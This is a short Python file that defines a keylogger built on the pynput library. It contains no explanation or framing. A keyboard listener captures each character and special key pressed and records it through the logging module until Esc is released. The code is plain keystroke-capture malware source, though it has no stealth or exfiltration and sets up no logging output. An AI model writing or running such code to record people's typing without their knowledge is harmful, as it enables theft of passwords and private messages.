import logging
from pynput import keyboard

def on_press(key):
    try:
        if hasattr(key, 'char') and key.char:
            logging.info(key.char)
        else:
            logging.info(f"Special key {key} pressed")
    except AttributeError:
        logging.info("Unknown key pressed")

def on_release(key):
    if key == keyboard.Key.esc:
        return False  # Stop the listener

def start_keylogger():
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()